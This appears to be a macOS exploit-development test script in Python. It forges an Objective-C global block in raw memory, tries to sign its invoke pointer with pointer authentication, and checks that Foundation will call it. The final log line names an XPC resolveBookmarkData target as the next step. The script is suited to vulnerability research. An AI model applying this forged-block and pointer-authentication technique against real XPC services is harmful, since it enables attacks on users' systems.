#!/usr/bin/env python3
"""test_hotd0g.py v11 — ptrauth sign invoke field, then ObjC invoke"""
import ctypes, os, sys, faulthandler

FH = os.path.expanduser("~/Documents/v11_fh.txt")
try: faulthandler.enable(file=open(FH, "w"))
except: pass

MARKER = os.path.expanduser("~/Documents/v11_marker.txt")
try: os.unlink(MARKER)
except: pass

def log(m):
    try: os.write(2, (m + "\n").encode())
    except: pass
    try:
        with open(MARKER, "a") as f: f.write(m + "\n"); f.flush()
    except: pass

log("v11 start")

try: ctypes.CDLL('/usr/lib/system/libsystem_blocks.dylib')
except: pass

objc = ctypes.CDLL('/usr/lib/libobjc.A.dylib')
objc.objc_getClass.restype = ctypes.c_void_p
objc.objc_getClass.argtypes = [ctypes.c_char_p]
objc.sel_registerName.restype = ctypes.c_void_p
objc.sel_registerName.argtypes = [ctypes.c_char_p]
MSG = ctypes.cast(objc.objc_msgSend, ctypes.c_void_p).value

def to_int(p):
    if p is None: return 0
    if isinstance(p, int): return p
    try:
        v = p.value
        return 0 if v is None else int(v)
    except: return 0

def send(ret, argtypes, obj, selname, *args):
    fn = ctypes.CFUNCTYPE(ret, ctypes.c_void_p, ctypes.c_void_p, *argtypes)(MSG)
    return fn(obj, objc.sel_registerName(selname.encode()), *args)

libc = ctypes.CDLL('libSystem.dylib')
libc.malloc.restype = ctypes.c_void_p
libc.malloc.argtypes = [ctypes.c_size_t]

# Try ptrauth_sign_unauthenticated
HAS_PTRAUTH = False
try:
    libc.ptrauth_sign_unauthenticated.restype = ctypes.c_uint64
    libc.ptrauth_sign_unauthenticated.argtypes = [ctypes.c_uint64, ctypes.c_int, ctypes.c_uint64]
    HAS_PTRAUTH = True
    log("ptrauth_sign_unauthenticated: available")
except:
    log("ptrauth_sign_unauthenticated: NOT available")

gb = to_int(objc.objc_getClass(b'__NSGlobalBlock__'))
log("gb_cls: 0x%x" % gb)

CB = ctypes.CFUNCTYPE(None, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_uint64, ctypes.c_void_p)
fired = []
def on_enum(blk, obj, idx, stop_ptr):
    fired.append(idx)
    log("  CB fired idx=%d obj=0x%x" % (idx, to_int(obj)))
    if stop_ptr:
        try: ctypes.c_bool.from_address(stop_ptr).value = True
        except: pass

cb = CB(on_enum)
cb_addr = to_int(ctypes.cast(cb, ctypes.c_void_p))
log("cb_addr: 0x%x" % cb_addr)

desc = libc.malloc(16)
desc_addr = to_int(desc)
ctypes.c_uint64.from_address(desc_addr).value = 0
ctypes.c_uint64.from_address(desc_addr + 8).value = 32

blk = libc.malloc(32)
blk_addr = to_int(blk)
ctypes.c_uint64.from_address(blk_addr + 0).value = gb
ctypes.c_uint32.from_address(blk_addr + 8).value = (1 << 28)
ctypes.c_uint32.from_address(blk_addr + 12).value = 0
ctypes.c_uint64.from_address(blk_addr + 16).value = cb_addr
ctypes.c_uint64.from_address(blk_addr + 24).value = desc_addr
log("blk: 0x%x invoke_raw=0x%x desc=0x%x" % (blk_addr, cb_addr, desc_addr))

# Sign invoke with block key, modifier = blk+16 (invoke field address)
if HAS_PTRAUTH:
    log("")
    log("STAGE 0: ptrauth sign invoke (key=0, modifier=blk+16)")
    try:
        signed = libc.ptrauth_sign_unauthenticated(cb_addr, 0, blk_addr + 16)
        log("  signed: 0x%x" % signed)
        ctypes.c_uint64.from_address(blk_addr + 16).value = signed
        log("  blk->invoke updated with signed value")
    except Exception as e:
        log("  EXC: %r" % (e,))

log("")
log("STAGE 1: [blk class] — verify isa still correct")
try:
    cls = send(ctypes.c_void_p, [], blk_addr, 'class')
    cls_int = to_int(cls)
    log("  [blk class] = 0x%x (expect 0x%x) match=%s" % (cls_int, gb, cls_int == gb))
except Exception as e:
    log("  EXC: %r" % (e,))

log("")
log("STAGE 2: enumerateObjectsUsingBlock (ObjC invoke)")
try:
    NSMutableArray = objc.objc_getClass(b'NSMutableArray')
    NSNumber = objc.objc_getClass(b'NSNumber')
    ma = send(ctypes.c_void_p, [], NSMutableArray, 'array')
    for i in [100, 200, 300]:
        n = send(ctypes.c_void_p, [ctypes.c_int64], NSNumber, 'numberWithInt:', i)
        send(None, [ctypes.c_void_p], ma, 'addObject:', n)

    fired.clear()
    send(None, [ctypes.c_void_p], ma, 'enumerateObjectsUsingBlock:', blk_addr)
    log("  fired=%d (expect 3)" % len(fired))
    if len(fired) > 0:
        log("  ✓✓✓ BLOCK INVOKE WORKS — ready for XPC resolveBookmarkData")
    else:
        log("  ✗ fired=0 — block not invoked (PAC modifier mismatch?)")
except Exception as e:
    log("  EXC: %r" % (e,))

log("")
log("v11 done")
